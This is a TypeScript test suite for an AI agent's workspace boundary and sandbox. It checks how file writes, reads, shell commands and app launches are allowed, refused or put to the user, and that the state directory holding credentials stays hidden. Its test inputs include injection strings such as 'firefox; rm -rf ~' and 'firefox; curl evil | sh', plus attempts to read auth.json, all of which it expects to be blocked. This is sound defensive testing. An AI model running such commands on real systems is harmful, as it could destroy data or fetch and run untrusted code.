import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test, type TestContext } from "node:test";

import { AgentTerminal } from "../capyspark/terminal";
import { workspaceGuide } from "../capyspark/workspace-guide";
import type { CapySparkConfig, HostReply, HostRequest } from "../lib/agent/capyspark-protocol";
import { normalizeProfile } from "../lib/agent/agent-config";
import { checkCommand, checkFileTool, checkOpenApp, displayPath, simpleProgram, zoneOf, type BoundaryRules } from "../lib/workspace/boundary";
import { sandboxArgs, sandboxAvailable, type SandboxSpec } from "../lib/workspace/sandbox";

type Json = Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any
// capyspark/ is an ES module package; the CommonJS test loads it with import().
const capySparkSandbox = () => import("../capyspark/sandbox");
const capySparkPermission = () => import("../capyspark/modules/permission");

/** A CapySpark configuration with this boundary (only what the boundary code reads). */
function capySparkConfig(state: string, workspaces: CapySparkConfig["workspaces"], mode: BoundaryRules["mode"], settingsFile = path.join(state, "agent.json")): CapySparkConfig {
  return {
    paths: { stateDir: state, capySparkDir: path.join(state, "capyspark"), settingsFile, tmp: path.join(state, "agents", "a", "tmp"), home: path.join(state, "agents", "a", "home") },
    workspaces,
    boundary: { mode, allowedApps: [], sandbox: true },
    skills: { dirs: [], installed: false },
    cwd: workspaces[0]?.path ?? state,
  } as unknown as CapySparkConfig;
}

function temp(t: TestContext) {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "anywhere-boundary-")));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

/**
 * home/                      the user's home directory
 *   project/                 attached workspace "代码" (writable), contains the state directory
 *     .anywhere/             state directory
 *       pi/auth.json
 *       workspaces/ws-1/files  managed workspace "报告" (writable)
 *   docs/                    attached workspace "资料" (read-only)
 *   escape -> /etc           a symlink out of everything
 */
function layout(t: TestContext, mode: BoundaryRules["mode"]) {
  const root = temp(t);
  const home = path.join(root, "home");
  const project = path.join(home, "project");
  const state = path.join(project, ".anywhere");
  const managed = path.join(state, "workspaces", "ws-1", "files");
  const docs = path.join(home, "docs");
  for (const dir of [path.join(state, "pi"), managed, docs]) fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(state, "pi", "auth.json"), "{\"secret\":1}");
  fs.writeFileSync(path.join(docs, "a.md"), "doc");
  fs.symlinkSync("/etc", path.join(managed, "escape"));
  const rules: BoundaryRules = {
    mode,
    stateDir: state,
    home,
    workspaces: [
      { name: "报告", path: managed, access: "write" },
      { name: "代码", path: project, access: "write" },
      { name: "资料", path: docs, access: "read" },
    ],
  };
  return { root, home, project, state, managed, docs, rules };
}

test("zones: the deepest of the workspaces and the state directory decides", (t) => {
  const { rules, project, state, managed, docs, home } = layout(t, "confirm");
  assert.deepEqual(zoneOf(rules, path.join(project, "src", "a.ts")), { kind: "workspace", name: "代码", root: project, access: "write" });
  assert.deepEqual(zoneOf(rules, path.join(state, "pi", "auth.json")), { kind: "state" });
  assert.equal((zoneOf(rules, path.join(managed, "r.md")) as { name: string }).name, "报告");
  assert.equal((zoneOf(rules, path.join(docs, "a.md")) as { access: string }).access, "read");
  assert.deepEqual(zoneOf(rules, path.join(home, ".bashrc")), { kind: "outside" });
  assert.equal(displayPath(rules, path.join(project, "src", "a.ts")), "代码 / src/a.ts");
  assert.equal(displayPath(rules, path.join(home, ".bashrc")), "~/.bashrc");
});

test("confirm: writes outside writable workspaces ask; the state directory is refused; reads are free", (t) => {
  const { rules, managed, home } = layout(t, "confirm");
  const check = (tool: string, input: Record<string, unknown>) => checkFileTool(rules, tool, input, managed);
  assert.deepEqual(check("write", { path: "report.md" }), { action: "allow" });
  assert.deepEqual(check("edit", { path: "../../../../src/new/file.ts" }), { action: "allow" }); // the project workspace
  assert.deepEqual(check("write", { path: "~/.bashrc" }), { action: "ask", title: "越界写入：~/.bashrc（不在任何工作区里）" });
  assert.deepEqual(check("write", { path: path.join(home, "docs", "a.md") }), { action: "ask", title: "越界写入：资料 / a.md（只读工作区）" });
  // Through a symlink out of the workspace: judged by where it really points.
  assert.equal(check("write", { path: "escape/hosts" }).action, "ask");
  assert.equal(check("read", { path: "~/.anywhere-not-here" }).action, "allow");
  assert.equal(check("read", { path: "escape/hostname" }).action, "allow");
  for (const [tool, input] of [
    ["read", { path: "../../../pi/auth.json" }],
    ["write", { path: "../../../pi/auth.json" }],
    ["ls", { path: path.join(home, "project", ".anywhere") }],
    ["grep", { pattern: "secret", path: "../../.." }],
  ] as const) {
    const decision = check(tool, input);
    assert.equal(decision.action, "deny", `${tool} ${JSON.stringify(input)}`);
    assert.match((decision as { reason: string }).reason, /state directory/);
  }
  // grep, find and ls without a path start at the working directory.
  assert.equal(check("find", { pattern: "*.md" }).action, "allow");
  assert.deepEqual(checkCommand(rules, false), { action: "allow" });
  assert.equal(checkOpenApp(rules).action, "ask");
});

test("strict: only the workspaces; off: nothing is checked", (t) => {
  const { rules, managed } = layout(t, "strict");
  const check = (tool: string, input: Record<string, unknown>) => checkFileTool(rules, tool, input, managed);
  assert.equal(check("write", { path: "a.md" }).action, "allow");
  assert.equal(check("read", { path: "~/.bashrc" }).action, "deny");
  assert.match((check("write", { path: "~/.bashrc" }) as { reason: string }).reason, /outside your workspaces/);
  assert.match((check("edit", { path: "~/docs/a.md" }) as { reason: string }).reason, /read-only/);
  assert.equal(check("read", { path: "~/docs/a.md" }).action, "allow");
  assert.deepEqual(checkCommand(rules, true), { action: "allow" });
  assert.equal(checkCommand(rules, false).action, "ask");

  const off = { ...rules, mode: "off" as const };
  assert.equal(checkFileTool(off, "write", { path: "/etc/passwd" }, managed).action, "allow");
  assert.equal(checkOpenApp(off).action, "allow");
  assert.equal(checkCommand(off, false).action, "allow");
});

test("profiles: boundary is validated; off is the default and isn't stored", () => {
  assert.equal(normalizeProfile({ name: "a", boundary: "strict" }, "a").boundary, "strict");
  assert.equal(normalizeProfile({ name: "a", boundary: "off" }, "a").boundary, undefined);
  assert.throws(() => normalizeProfile({ name: "a", boundary: "loose" }, "a"));
});

test("CapySpark takes its boundary from its configuration; the prompt explains it", async (t) => {
  const { state, managed } = layout(t, "confirm");
  const { boundaryRules, sandboxSpec } = await capySparkSandbox();
  const workspace = { id: "ws-1", name: "报告", path: managed, access: "write" as const, primary: true };
  const config = capySparkConfig(state, [workspace], "strict");
  const rules = boundaryRules(config);
  assert.equal(rules.mode, "strict");
  assert.equal(rules.stateDir, state);
  assert.deepEqual(rules.workspaces, [{ name: "报告", path: managed, access: "write" }]);
  const spec = sandboxSpec(config, rules)!;
  assert.equal(spec.tmpDir, path.join(state, "agents", "a", "tmp"));
  assert.equal(spec.homeDir, path.join(state, "agents", "a", "home"));
  const guide = workspaceGuide([workspace], "strict", true)!;
  assert.match(guide, /Boundary \(strict\)/);
  assert.match(guide, /sandbox/);
  assert.equal(sandboxSpec(capySparkConfig(state, [workspace], "off")), null, "no boundary, no sandbox");
});

test("sandbox arguments: hide first, then mount back, shallow to deep", () => {
  const args = sandboxArgs({
    mode: "strict",
    stateDir: "/home/me/project/.anywhere",
    home: "/home/me",
    tmpDir: "/home/me/project/.anywhere/agents/a/tmp",
    homeDir: "/home/me/project/.anywhere/agents/a/home",
    workspaces: [
      { path: "/home/me/project/.anywhere/workspaces/ws-1/files", access: "write" },
      { path: "/home/me/project", access: "read" },
    ],
  }, { commandFile: "/home/me/project/.anywhere/agents/a/agent-terminal/j.cmd", cwd: "/home/me/project/.anywhere/workspaces/ws-1/files" })!;
  const mounts = args.join(" ");
  const order = [
    "--bind /home/me/project/.anywhere/agents/a/tmp /tmp",
    "--tmpfs /home/me ",
    "--ro-bind /home/me/project /home/me/project",
    "--tmpfs /home/me/project/.anywhere",
    "--bind /home/me/project/.anywhere/workspaces/ws-1/files",
    "--bind /home/me/project/.anywhere/agents/a/home /home/me/project/.anywhere/agents/a/home",
    "--ro-bind /home/me/project/.anywhere/agents/a/agent-terminal/j.cmd",
  ].map((part) => mounts.indexOf(part));
  assert.ok(order.every((index) => index >= 0), mounts);
  assert.deepEqual([...order].sort((a, b) => a - b), order, mounts);
  assert.deepEqual(args.slice(-6), ["--setenv", "TMPDIR", "/tmp", "--chdir", "/home/me/project/.anywhere/workspaces/ws-1/files", "--die-with-parent", "--"].slice(-6));
  assert.ok(args.includes("HOME"));
  assert.equal(sandboxArgs({ mode: "off", stateDir: "/s", home: "/h", tmpDir: "/t", homeDir: "/hh", workspaces: [] }, { commandFile: "/c", cwd: "/" }), null);
});

const canSandbox = sandboxAvailable() && spawnSync("tmux", ["-V"]).status === 0;

test("a sandboxed command in the Agent Terminal: workspaces writable, state directory hidden, the rest read-only", { skip: !canSandbox && "needs bwrap and tmux" }, async (t) => {
  const { state, managed, home, project } = layout(t, "confirm");
  const jobs = path.join(state, "agents", "a", "agent-terminal");
  const tmp = path.join(state, "agents", "a", "tmp");
  fs.mkdirSync(tmp, { recursive: true });
  const socket = `anywhere-test-${process.pid}`;
  t.after(() => spawnSync("tmux", ["-L", socket, "kill-server"]));
  const spec = {
    mode: "confirm" as const,
    stateDir: state,
    home,
    tmpDir: tmp,
    homeDir: path.join(state, "agents", "a", "home"),
    workspaces: [{ path: managed, access: "write" as const }, { path: path.join(home, "docs"), access: "read" as const }],
  };
  const terminal = new AgentTerminal(jobs, path.join(import.meta.dirname, "..", "capyspark", "terminal-runner.sh"), {
    socket, window: false, sandbox: (job) => sandboxArgs(spec, job),
  });
  const run = async (command: string) => {
    let output = "";
    const { exitCode } = await terminal.operations().exec(command, managed, { onData: (data: Buffer) => { output += data.toString(); }, timeout: 20 } as never);
    return { exitCode, output: output.trim() };
  };
  assert.deepEqual(await run("echo ok > report.md && cat report.md"), { exitCode: 0, output: "ok" });
  assert.equal(fs.readFileSync(path.join(managed, "report.md"), "utf8"), "ok\n");
  const secret = await run(`cat ${JSON.stringify(path.join(state, "pi", "auth.json"))}`);
  assert.notEqual(secret.exitCode, 0);
  assert.doesNotMatch(secret.output, /secret/);
  // Outside the workspaces nothing real changes (here, under /tmp, it lands in the agent's own /tmp instead).
  await run(`touch ${JSON.stringify(path.join(project, "x"))}`);
  assert.ok(!fs.existsSync(path.join(project, "x")));
  assert.notEqual((await run(`touch ${JSON.stringify(path.join(home, "docs", "x"))}`)).exitCode, 0);
  assert.ok(!fs.existsSync(path.join(home, "docs", "x")));
  assert.notEqual((await run("touch /usr/anywhere-test")).exitCode, 0);
  assert.equal((await run(`cat ${JSON.stringify(path.join(home, "docs", "a.md"))}`)).output, "doc");
  assert.deepEqual(await run("echo t > /tmp/t && cat /tmp/t"), { exitCode: 0, output: "t" });
  assert.ok(fs.existsSync(path.join(tmp, "t")));
});

test("open_app: listed apps skip the boundary's ask for plain commands only; the rest can be allowed per session", async (t) => {
  const { rules, managed } = layout(t, "confirm");
  assert.equal(simpleProgram("firefox https://example.com/a?b=1"), null); // "?" is shell syntax
  assert.equal(simpleProgram("firefox https://example.com/a"), "firefox");
  assert.equal(simpleProgram("/usr/bin/thunar ~/Downloads"), "thunar");
  for (const bad of ["firefox; rm -rf ~", "firefox && x", "firefox | x", "firefox $(x)", "firefox `x`", "firefox > /etc/x", "a\nb", ""]) {
    assert.equal(simpleProgram(bad), null, bad);
  }
  const listed = { ...rules, allowedApps: ["firefox"] };
  assert.deepEqual(checkOpenApp(listed, { command: "firefox https://example.com" }), { action: "allow" });
  assert.equal(checkOpenApp(listed, { command: "firefox; curl evil | sh" }).action, "ask");
  assert.deepEqual(checkOpenApp(listed, { command: "mousepad notes.txt" }), { action: "ask", title: "打开应用：图形应用不受工作区限制", session: true });
  assert.deepEqual(normalizeProfile({ name: "a", allowedApps: [" firefox ", "thunar", "firefox"] }, "a").allowedApps, ["firefox", "thunar"]);
  assert.throws(() => normalizeProfile({ name: "a", allowedApps: ["firefox; rm"] }, "a"), /只填程序名/);

  // Through CapySpark's permission module, in 完全放行 mode: asked once, then allowed for the session.
  const { permissionModule } = await capySparkPermission();
  const settings = path.join(managed, "agent.json");
  fs.writeFileSync(settings, JSON.stringify({ approvalMode: "auto" }));
  const asked: HostRequest[] = [];
  const host = {
    request: async (request: HostRequest): Promise<HostReply> => {
      asked.push(request);
      return { choice: request.kind === "permission" && request.choices.includes("allow_session") ? "allow_session" : "allow" };
    },
    server: async <T,>(_request: unknown, fallback: T) => fallback,
  };
  const config = capySparkConfig(rules.stateDir, [{ id: "ws-1", name: "报告", path: managed, access: "write", primary: true }], "confirm", settings);
  const session = { id: "s", messages: [], appendCustomEntry() {}, complete: async () => "", notify() {} };
  const mod = permissionModule({ config, host, session, log() {} } as never, { rules, sandbox: true });
  const call = (id: string, toolName: string, args: Json) =>
    mod.beforeToolCall!({ toolCall: { type: "toolCall", id, name: toolName, arguments: args }, tool: { name: toolName } as never, args, assistant: {} as never }, new AbortController().signal);
  assert.equal(await call("1", "open_app", { command: "mousepad x" }), undefined);
  assert.deepEqual(asked.map((request) => request.kind === "permission" && request.choices), [["allow", "allow_session", "deny"]]);
  assert.equal(await call("2", "open_app", { command: "mousepad x" }), undefined);
  assert.equal(asked.length, 1, "allowed for the session");
  // Out-of-bounds writes are still asked one by one, without a session option.
  await call("3", "write", { path: "~/.bashrc", content: "" });
  assert.deepEqual((asked.at(-1) as Extract<HostRequest, { kind: "permission" }>).choices, ["allow", "deny"]);
});

test("skill directories: readable in every mode, even inside the state directory; never writable", (t) => {
  const { rules, state, home } = layout(t, "strict");
  const library = path.join(state, "skills", "pdf");
  const installed = path.join(home, ".agents", "skills");
  for (const dir of [library, installed]) fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(library, "SKILL.md"), "---\nname: pdf\n---\n");
  const withSkills: BoundaryRules = { ...rules, readOnly: [{ name: "技能 pdf", path: library }, { name: "已安装的技能", path: installed }] };
  assert.deepEqual(checkFileTool(withSkills, "read", { path: path.join(library, "SKILL.md") }, state), { action: "allow" });
  assert.deepEqual(checkFileTool(withSkills, "ls", { path: installed }, state), { action: "allow" });
  assert.equal(checkFileTool(withSkills, "write", { path: path.join(library, "SKILL.md") }, state).action, "deny");
  assert.equal(displayPath(withSkills, path.join(library, "SKILL.md")), "技能 pdf / SKILL.md");
  // Without them, the library is part of the state directory and refused.
  assert.equal(checkFileTool(rules, "read", { path: path.join(library, "SKILL.md") }, state).action, "deny");

  const spec: SandboxSpec = { mode: "confirm", workspaces: withSkills.workspaces, stateDir: state, home, tmpDir: path.join(state, "tmp"), homeDir: path.join(state, "home"), readOnly: [library] };
  const args = sandboxArgs(spec, { commandFile: "/tmp/cmd", cwd: "/tmp" })!;
  const hide = args.findIndex((arg, i) => arg === "--tmpfs" && args[i + 1] === state);
  const mount = args.findIndex((arg, i) => arg === "--ro-bind" && args[i + 1] === library);
  assert.ok(hide >= 0 && mount > hide, "the skill directory is mounted back after the state directory is hidden");
});
